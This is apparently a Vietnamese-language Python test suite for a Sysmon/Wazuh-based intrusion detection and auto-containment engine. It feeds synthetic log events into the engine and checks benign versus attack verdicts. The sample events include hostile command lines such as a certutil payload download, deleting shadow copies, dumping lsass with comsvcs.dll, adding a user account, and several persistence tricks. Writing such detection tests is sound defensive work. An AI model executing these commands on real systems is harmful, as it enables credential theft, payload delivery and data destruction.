#!/usr/bin/env python3
"""Tự kiểm tra phần phát hiện bằng dữ liệu mẫu, không cần Wazuh và không gửi lệnh tới máy nào.

Cách dùng:  python3 scripts/test_phat_hien.py
"""
import json
import os
import sys
from datetime import datetime, timedelta

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
sys.path.insert(0, ROOT)
os.chdir(ROOT)

from config import settings
from core import wazuh_client
from core.parser import is_powershell_self_test, parse_records, unescape_log_text
from engines import prioritizer
from engines.behavioral import run_behavioral_analysis
from engines.correlation import run_correlation_analysis
from engines.hypothesis import run_hypothesis_analysis

prioritizer.load_validations = dict  # Không để kết luận cũ của lab ảnh hưởng kết quả

PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
CMD = r"C:\Windows\System32\cmd.exe"
EXPLORER = r"C:\Windows\explorer.exe"
CHROME = r"C:\Program Files\Google\Chrome\Application\chrome.exe"
TMP = "C:\\Users\\TTT\\AppData\\Local\\Temp\\"
PUB = "C:\\Users\\Public\\TH_Admin_Stealth\\"
POLICY = {"start_hour": 8, "end_hour": 18, "workdays": [0, 1, 2, 3, 4], "agent_overrides": {}}
RESULTS = []


def as_wazuh(text):
    """Ghi giống Wazuh: nhân đôi dấu \\ và mã hóa ký tự HTML."""
    text = text.replace("\\", "\\\\").replace('"', '\\"')
    return text.replace("&", "&amp;").replace(">", "&gt;").replace("<", "&lt;")


def event(eid, **fields):
    return eid, fields


def run(user, events, mature, agent="Remote-PC-002", hour=20, gap=1):
    hits = []
    start = datetime(2026, 12, 28, hour - 7)  # Thứ Hai, hour theo giờ Việt Nam
    for i, (eid, fields) in enumerate(events):
        data = {"user": user, "logonId": "0x9999", "processGuid": f"{{{i}}}", **fields}
        hits.append({
            "_id": str(i),
            "_source": {
                "@timestamp": (start + timedelta(seconds=gap * i)).isoformat() + "Z",
                "agent": {"id": "002", "name": agent, "ip": "192.168.64.130"},
                "data": {"win": {
                    "system": {"eventID": str(eid)},
                    "eventdata": {k: as_wazuh(v) for k, v in data.items()},
                }},
            },
        })
    profile = {"schema_version": 2, "agents": {agent: {
        "sample_hours": 48 if mature else 2, "maturity": "MATURE" if mature else "IMMATURE",
        "hourly_volume_mean": 10, "hourly_volume_std": 2, "hourly_stats_by_eid": {},
        "known_parent_child": {}, "known_user_procs": {}, "known_file_writers": {},
        "known_reg_writers": {}, "known_net_flows": {},
    }}}
    records = [r for r in parse_records(hits) if not is_powershell_self_test(r)]
    hyp = run_hypothesis_analysis(records)
    beh = run_behavioral_analysis(records, profile, POLICY)
    result = {"total_events": len(records), **hyp, **beh}
    result.update(run_correlation_analysis(records, hyp["k1_signals"], beh["k2_signals"]))
    cases = prioritizer.run_risk_prioritization(result, profile)["prioritized_cases"]
    return (cases[0] if cases else None), hyp["k1_signals"]


def check(name, ok, note=""):
    RESULTS.append(ok)
    print(f"[{'ĐẠT' if ok else 'KHÔNG ĐẠT'}] {name}{' | ' + note if note else ''}")


def check_case(name, expected, user, events, **kw):
    for mature in (False, True):
        case, _ = run(user, events, mature, **kw)
        got = case["response_policy"] if case else "KHÔNG CÓ HỒ SƠ"
        score = f"{case['priority_score']}đ {case['priority_tier']}" if case else "-"
        label = "đủ dữ liệu nền" if mature else "ít dữ liệu nền"
        check(f"{name} ({label})", got == expected if expected != "KHÔNG KHÓA" else got not in {"AUTO_CONTAIN", "REQUIRE_APPROVAL"}, f"{score}, {got}")


def rules(events, user=r"WIN10\TTT"):
    return {reason for s in run(user, events, False)[1] for reason in s["high_risk"]}


KB1 = [
    event(11, image=PS, targetFilename=TMP + r"TH_Stealth_Lab\svchost_upd.exe"),
    event(1, image=TMP + r"TH_Stealth_Lab\svchost_upd.exe", parentImage=PS,
          originalFileName="Cmd.Exe",
          commandLine='"' + TMP + r'TH_Stealth_Lab\svchost_upd.exe" /c "w^h^o^a^m^i /a^l^l > NUL 2>&1"'),
    event(1, image=CMD, parentImage=r"C:\Windows\System32\forfiles.exe", commandLine="/c echo TH_STEALTH_PROXY_OK > NUL"),
    event(11, image=PS, targetFilename=TMP + r"TH_Stealth_Lab\report.txt:hidden.ps1"),
    event(13, image=PS, targetObject=r"HKU\S-1-5-21-1-2-3-1001\Environment\UserInitMprLogonScript", details="cmd.exe /c exit"),
    event(2, image=PS, targetFilename=TMP + r"TH_Stealth_Lab\report.txt",
          creationUtcTime="2019-06-15 01:30:00.000", previousCreationUtcTime="2026-12-28 13:00:03.120"),
]
KB2 = [
    event(1, image=r"C:\Windows\System32\wbem\WMIC.exe", parentImage=PS,
          commandLine=r'"C:\Windows\System32\wbem\WMIC.exe" process call create "cmd.exe /c whoami > NUL"'),
    event(11, image=PS, targetFilename=PUB + "maint.bat"),
    event(1, image=r"C:\Windows\System32\attrib.exe", parentImage=PS,
          commandLine=r'"C:\Windows\system32\attrib.exe" +h +s ' + PUB + "maint.bat"),
    event(13, image=PS, targetObject=r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\TH_DummyApp.exe\Debugger", details=PUB + "maint.bat"),
    event(1, image=r"C:\Windows\System32\schtasks.exe", parentImage=PS,
          commandLine=r'"C:\Windows\system32\schtasks.exe" /Create /TN TH_Lab /TR x /SC ONCE /ST 23:59 /F'),
]


def main():
    print("== 1. Chuẩn hóa log ==")
    for original in (r"C:\Users\TTT\a.exe", r"\\maychu\chung\a.exe", r'"C:\a b\x.exe" /c "dir > NUL"', r"WIN10\TTT"):
        check(f"Đọc đúng {original}", unescape_log_text(as_wazuh(original)) == original)
    check("Giữ nguyên đường dẫn mạng vốn đã đúng", unescape_log_text(r"\\maychu\chung\a.exe") == r"\\maychu\chung\a.exe")

    print("\n== 2. Việc bình thường, không được khóa ==")
    user = r"WIN10\TTT"
    check_case("Mở Chrome và Notepad buổi tối", "KHÔNG KHÓA", user, [
        event(1, image=CHROME, parentImage=EXPLORER, commandLine=f'"{CHROME}"'),
        event(1, image=r"C:\Windows\System32\notepad.exe", parentImage=EXPLORER, commandLine="notepad.exe"),
    ])
    check_case("Bấm link trong Outlook", "KHÔNG KHÓA", user, [
        event(1, image=CHROME, parentImage=r"C:\Program Files\Microsoft Office\outlook.exe", commandLine=f'"{CHROME}" -- "https://hutech.edu.vn"'),
        event(1, image=CHROME, parentImage=CHROME, commandLine=f'"{CHROME}" --type=renderer'),
    ])
    check_case("Mở PowerShell xem IP", "KHÔNG KHÓA", user, [
        event(1, image=PS, parentImage=EXPLORER, commandLine=f'"{PS}"'),
        event(1, image=r"C:\Windows\System32\ipconfig.exe", parentImage=PS, commandLine=r'"C:\Windows\system32\ipconfig.exe" /all'),
        event(11, image=PS, targetFilename=TMP + "__PSScriptPolicyTest_df5cmjvu.ncz.ps1"),
    ])
    zoom = r"C:\Program Files\Zoom\bin\Zoom.exe"
    check_case("Họp Zoom buổi tối", "KHÔNG KHÓA", user, [
        event(1, image=zoom, parentImage=EXPLORER, commandLine=f'"{zoom}"'),
        event(3, image=zoom, destinationIp="8.8.4.4", destinationPort="443"),
    ])
    check_case("Admin xem thông tin máy", "KHÔNG KHÓA", r"WIN10\Admin", [
        event(1, image=r"C:\Windows\System32\whoami.exe", parentImage=CMD, commandLine="whoami"),
        event(1, image=r"C:\Windows\System32\systeminfo.exe", parentImage=CMD, commandLine="systeminfo"),
    ], agent="Win10")

    csc = r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe"
    check_case("Script báo trạng thái máy của hệ thống", "KHÔNG KHÓA", user, [
        event(11, image=PS, targetFilename=TMP + "a0yysn1e.cmdline"),
        event(11, image=PS, targetFilename=TMP + "a0yysn1e.dll"),
        event(1, image=csc, parentImage=PS, commandLine=f'"{csc}" /noconfig /fullpaths @"{TMP}a0yysn1e.cmdline"'),
        event(11, image=csc, targetFilename=TMP + "a0yysn1e.dll"),
    ])
    net = r"C:\Windows\System32\net.exe"
    check_case("Lệnh khóa tài khoản do chính hệ thống gửi", "KHÔNG KHÓA", r"NT AUTHORITY\SYSTEM", [
        event(1, image=net, parentImage=PS, commandLine=f'"{net}" user TTT /active:no', processGuid="{a}"),
        event(1, image=r"C:\Windows\System32\net1.exe", parentImage=net, commandLine="net1 user TTT /active:no", processGuid="{b}", parentProcessGuid="{a}"),
    ])

    app = "C:\\Users\\TTT\\AppData\\Local\\Discord\\"
    run_key = r"HKU\S-1-5-21-1-2-3-1001\Software\Microsoft\Windows\CurrentVersion\Run\Discord"
    autostart = event(13, image=app + r"app-1.0.9\Discord.exe", targetObject=run_key, details=f'"{app}Update.exe" --processStart Discord.exe')
    check_case("Discord tự bật cùng Windows", "KHÔNG KHÓA", user, [
        event(1, image=app + r"app-1.0.9\Discord.exe", parentImage=EXPLORER, commandLine="Discord.exe"), autostart])

    print("\n== 3. Tấn công, phải bắt được ==")
    check_case("Kịch bản 1: tài khoản thường, máy từ xa", "AUTO_CONTAIN", user, KB1)
    check_case("Kịch bản 1 trong giờ làm việc", "AUTO_CONTAIN", user, KB1, hour=10)
    check_case("Kịch bản 2: tài khoản Admin", "REQUIRE_APPROVAL", r"WIN10\Admin", KB2, agent="Win10")

    print("\n== 3b. Tấn công chậm, mỗi bước cách nhau lâu ==")
    for minutes in (20, 60, 180):
        check_case(f"Kịch bản 1, cách nhau {minutes} phút", "REQUIRE_APPROVAL", user, KB1, hour=8, gap=minutes * 60)
        check_case(f"Kịch bản 2, cách nhau {minutes} phút", "REQUIRE_APPROVAL", r"WIN10\Admin", KB2, agent="Win10", hour=8, gap=minutes * 60)
    hour_gap = {"hour": 8, "gap": 3600}
    slow = run(user, KB1, True, **hour_gap)[0]
    check("Hồ sơ ghi rõ nghi tấn công chậm và gom đủ các bước", slow["title"].startswith("Nghi tấn công chậm") and slow["event_count"] >= 5)
    check("Thêm bước mới thì vẫn là một hồ sơ", run(user, KB1[1:3], True, **hour_gap)[0]["case_id"] == slow["case_id"])
    prioritizer.load_validations = lambda: {slow["case_id"]: {"verdict": "BENIGN_ADMIN", "validated_at": "2026-12-29 00:00:00"}}
    check("Đã đánh dấu an toàn thì không đòi duyệt lại", run(user, KB1[1:], True, **hour_gap)[0]["response_policy"] == "MONITOR_ONLY")
    prioritizer.load_validations = dict
    watch = run(user, KB1[5:], True, **hour_gap)[0]
    check("Một dấu hiệu đứng lẻ chỉ để theo dõi", watch["response_policy"] == "MONITOR_ONLY" and watch["priority_tier"].startswith("P3"), watch["title"])
    check_case("Lặp lại cùng một kỹ thuật cả ngày", "MONITOR_ONLY", user, [KB1[5]] * 6, **hour_gap)
    for name, who, events in (
        ("Mở ứng dụng văn phòng", user, [event(1, image=CHROME, parentImage=EXPLORER, commandLine="chrome.exe"), event(1, image=CMD, parentImage=EXPLORER, commandLine="cmd.exe")] * 3),
        ("Admin xem thông tin máy", r"WIN10\Admin", [event(1, image=r"C:\Windows\System32\whoami.exe", parentImage=CMD, commandLine="whoami"),
                                                     event(1, image=r"C:\Windows\System32\systeminfo.exe", parentImage=CMD, commandLine="systeminfo")] * 3),
    ):
        check_case(f"{name} rải rác cả ngày", "KHÔNG KHÓA", who, events, **hour_gap)

    print("\n== 3c. Chia theo độ nặng, có cả sự kiện mở PowerShell ==")
    opened = event(1, image=PS, parentImage=EXPLORER, commandLine=f'"{PS}"', processGuid="{ps}")
    whoami = event(1, image=r"C:\Windows\System32\whoami.exe", parentImage=PS, commandLine="whoami",
                   processGuid="{w}", parentProcessGuid="{ps}")

    def from_ps(item):
        eid, fields = item
        return event(eid, **{**fields, "processGuid": "{x}" if eid == 1 else "{ps}", "parentProcessGuid": "{ps}"})

    for name, item in (
        ("Lùi ngày tạo tệp", KB1[5]), ("Sửa Registry tự chạy", KB1[4]), ("Giấu script trong ADS", KB1[3]),
        ("Tạo tác vụ định kỳ", KB2[4]), ("Chiếm quyền thực thi IFEO", KB2[3]),
    ):
        check_case(f"{name}: dễ nhầm, chỉ chờ duyệt", "REQUIRE_APPROVAL", user, [opened, from_ps(item)])
    check_case("Hai kỹ thuật dễ nhầm trong cùng chuỗi", "AUTO_CONTAIN", user, [opened, from_ps(KB1[5]), from_ps(KB1[4])])
    reg = r"C:\Windows\System32\reg.exe"
    check_case("Một lệnh ghi khóa Run để lại 2 dấu hiệu", "REQUIRE_APPROVAL", user, [
        opened,
        event(1, image=reg, parentImage=PS, processGuid="{r}", parentProcessGuid="{ps}",
              commandLine=r"reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v a /d notepad.exe"),
        event(13, image=reg, processGuid="{r}", details="notepad.exe",
              targetObject=r"HKU\S-1-5-21-1\Software\Microsoft\Windows\CurrentVersion\Run\a"),
    ])

    system32 = "C:\\Windows\\System32\\"
    severe = {
        "PowerShell Base64": (PS, CMD, "powershell.exe -enc " + "A" * 40),
        "Word mở PowerShell": (PS, r"C:\Program Files\Microsoft Office\winword.exe", "powershell.exe"),
        "certutil tải tệp": (system32 + "certutil.exe", CMD, "certutil -urlcache -f http://1.2.3.4/a.exe a.exe"),
        "Xóa bản sao lưu": (system32 + "vssadmin.exe", CMD, "vssadmin delete shadows /all"),
        "Lấy mật khẩu từ lsass": (system32 + "rundll32.exe", CMD, "rundll32.exe comsvcs.dll, MiniDump 624 a.dmp full"),
        "Tạo tài khoản mới": (system32 + "net.exe", CMD, "net user moi 123 /add"),
    }
    for name, (image, parent, command) in severe.items():
        item = event(1, image=image, parentImage=parent, commandLine=command)
        check_case(f"{name}: rất nặng, tự khóa ngay", "AUTO_CONTAIN", user, [item, whoami])
        case = run(user, [item], True)[0]
        check(f"{name}: đứng một mình cũng đủ để tự khóa", case["response_policy"] == "AUTO_CONTAIN", f"{case['priority_score']}đ")
        case = run(r"WIN10\Admin", [item, whoami], True, agent="Win10")[0]
        check(f"{name}: Admin không bị tự khóa", case["response_policy"] == "REQUIRE_APPROVAL", case["response_policy"])
    rules_in_use = settings.SUSPICIOUS_CMD_RULES + settings.PERSISTENCE_REG_RULES + settings.PERSISTENCE_FILE_RULES
    names = [r[1] for r in rules_in_use] + ["Tiến trình cha bất thường"]
    unused = [s for s in settings.SEVERE_SIGNS + settings.AUTOSTART_SIGNS if not any(n.startswith(s) for n in names)]
    check("Tên trong danh sách độ nặng khớp với luật đang dùng", not unused, ", ".join(unused))

    print("\n== 4. Từng dấu hiệu có luật riêng ==")
    for name, i, kb, expected in (
        ("KB1.1 Thả chương trình giả mạo vào Temp", 0, KB1, "Thả tệp nhị phân"),
        ("KB1.1 Chạy cmd.exe dưới tên svchost_upd.exe", 1, KB1, "Giả mạo tên: svchost_upd.exe thực chất là cmd.exe"),
        ("KB1.2 Che giấu lệnh bằng ^", 1, KB1, "Chèn ký tự ^"),
        ("KB1.3 Chạy lệnh vòng qua forfiles", 2, KB1, "Chạy lệnh gián tiếp"),
        ("KB1.4 Giấu script trong ADS", 3, KB1, "luồng dữ liệu ẩn"),
        ("KB1.4 Lùi ngày tạo tệp", 5, KB1, "Lùi ngày tạo tệp"),
        ("KB1.5 UserInitMprLogonScript", 4, KB1, "UserInitMprLogonScript"),
        ("KB2.1 wmic tạo tiến trình", 0, KB2, "Tạo tiến trình qua WMI"),
        ("KB2.2 Thả .bat vào Public", 1, KB2, "Thả script"),
        ("KB2.2 attrib ẩn tệp", 2, KB2, "Ẩn tệp"),
        ("KB2.3 IFEO", 3, KB2, "Chiếm quyền thực thi"),
        ("KB2.4 schtasks /Create", 4, KB2, "Thiết lập duy trì"),
    ):
        found = rules([kb[i]])
        check(name, any(expected in f for f in found), "; ".join(sorted(found)))
        case, _ = run(r"WIN10\Admin" if kb is KB2 else user, kb, False, agent="Win10" if kb is KB2 else "Remote-PC-002")
        check(f"{name}: có tên trong hồ sơ", expected in json.dumps(case, ensure_ascii=False, default=str))
    check("ADS qua Sysmon ID 15", any("luồng dữ liệu ẩn" in f for f in rules([event(15, image=PS, targetFilename=TMP + "a.txt:x.ps1")])))
    for name, ev in (
        ("Tệp tải từ Internet (Zone.Identifier)", event(15, image=CHROME, targetFilename=r"C:\Users\TTT\Downloads\a.exe:Zone.Identifier")),
        ("Giải nén tệp cũ bằng 7-Zip", event(2, image=r"C:\Program Files\7-Zip\7zG.exe", targetFilename=TMP + "a.txt",
                                             creationUtcTime="2019-06-15 01:30:00.000", previousCreationUtcTime="2026-12-28 13:00:03.120")),
        ("Ngày tạo chỉ lệch vài giờ", event(2, image=PS, targetFilename=TMP + "a.txt",
                                           creationUtcTime="2026-12-28 09:00:00.000", previousCreationUtcTime="2026-12-28 13:00:03.120")),
        ("svchost.exe thật của Windows", event(1, image=r"C:\Windows\System32\svchost.exe", parentImage=r"C:\Windows\System32\services.exe",
                                              originalFileName="svchost.exe", commandLine="svchost.exe -k netsvcs")),
        ("cmd.exe không đổi tên", event(1, image=CMD, parentImage=EXPLORER, originalFileName="Cmd.Exe", commandLine="cmd.exe")),
    ):
        check(f"{name} không bị coi là nguy hiểm", not rules([ev]))
    for name, image, value in (
        ("PowerShell ghi khóa Run", PS, app + "Update.exe"),
        ("Ứng dụng ghi khóa Run trỏ sang thư mục khác", app + "Discord.exe", r"C:\Users\TTT\AppData\Roaming\evil\a.exe"),
        ("Tệp trong Temp tự ghi khóa Run", TMP + "a.exe", TMP + "a.exe"),
        ("Khóa Run gọi PowerShell", app + "Discord.exe", "powershell.exe -w hidden"),
    ):
        check(name, bool(rules([event(13, image=image, targetObject=run_key, details=value)])))
    check("Thả .dll lạ vào Temp, không phải do biên dịch", bool(rules([event(11, image=PS, targetFilename=TMP + "mimikatz.dll")])))
    check("net.exe tạo tài khoản", bool(rules([event(1, image=net, parentImage=CMD, commandLine=f'"{net}" user moi 123 /add')])))
    check("net.exe chỉ xem tài khoản thì không tính là nguy hiểm", not rules([event(1, image=net, parentImage=CMD, commandLine=f'"{net}" user TTT')]))

    print("\n== 5. Lọc tệp PowerShell tự tạo ==")
    probe = {"event_id": "11", "image_name": "powershell.exe", "target_filename": TMP + "__PSScriptPolicyTest_df5cmjvu.ncz.ps1"}
    check("Bỏ qua tệp kiểm tra thật", is_powershell_self_test(probe))
    check("Không bỏ qua khi chương trình khác tạo", not is_powershell_self_test({**probe, "image_name": "evil.exe"}))
    check("Không bỏ qua tên gần giống", not is_powershell_self_test({**probe, "target_filename": TMP + "__PSScriptPolicyTest_evil.ps1"}))

    print("\n== 6. Lấy đủ log khi vượt một trang ==")
    logs = [{"_id": str(i), "_source": {"@timestamp": f"2026-12-28T{i // 3 // 3600:02d}:{i // 3 // 60 % 60:02d}:{i // 3 % 60:02d}Z"}} for i in range(12001)]
    logs.sort(key=lambda h: h["_source"]["@timestamp"], reverse=True)

    def fake_search(query, timeout=30):
        limit = query["query"]["bool"]["must"][1]["range"]["@timestamp"].get("lte", "9")
        return [h for h in logs if h["_source"]["@timestamp"] <= limit][:query["size"]], None

    real_search, wazuh_client._post_search = wazuh_client._post_search, fake_search
    check("Lấy đủ 12.001 sự kiện", len(wazuh_client.fetch_sysmon_logs()[0]) == 12001)
    check("Dừng đúng giới hạn", len(wazuh_client.fetch_sysmon_logs(size=7000)[0]) == 7000)
    wazuh_client._post_search = lambda query, timeout=30: ([], "mất kết nối")
    check("Mất kết nối thì báo lỗi, không trả dữ liệu thiếu", wazuh_client.fetch_sysmon_logs() == ([], "mất kết nối"))
    wazuh_client._post_search = real_search

    print("\n== 7. Log hỏng và hồ sơ đã kiểm chứng ==")
    now = "2026-12-28T13:00:00Z"
    good = {"_id": "1", "_source": {"@timestamp": now, "agent": {"name": "Win10"}, "data": {"win": {"system": {"eventID": "1"}}}}}
    broken = [{}, {"_source": None}, {"_source": {"@timestamp": "sai"}}, {"_source": {"@timestamp": now, "data": "sai"}}]
    nulls = {"_source": {"@timestamp": now, "agent": None, "data": {"win": {"system": None, "eventdata": None}}}}
    check("Bỏ qua dòng log hỏng, vẫn đọc dòng tốt", len(parse_records([*broken, good, nulls])) == 2)

    case_id = run(user, KB1, False)[0]["case_id"]
    for validated_at, expected in (("2026-12-28 21:00:00", "MONITOR_ONLY"), ("2026-12-28 19:00:00", "AUTO_CONTAIN")):
        prioritizer.load_validations = lambda _t=validated_at: {case_id: {"verdict": "BENIGN_ADMIN", "validated_at": _t}}
        case = run(user, KB1, False)[0]
        moment = "trước" if expected == "MONITOR_ONLY" else "sau"
        check(f"Tấn công xảy ra {moment} lúc đánh dấu an toàn", case["response_policy"] == expected and bool(case["validation"]) == (moment == "trước"), case["response_policy"])
    prioritizer.load_validations = dict

    print(f"\nKẾT QUẢ: {sum(RESULTS)}/{len(RESULTS)} đạt")
    return 0 if all(RESULTS) else 1


if __name__ == "__main__":
    sys.exit(main())
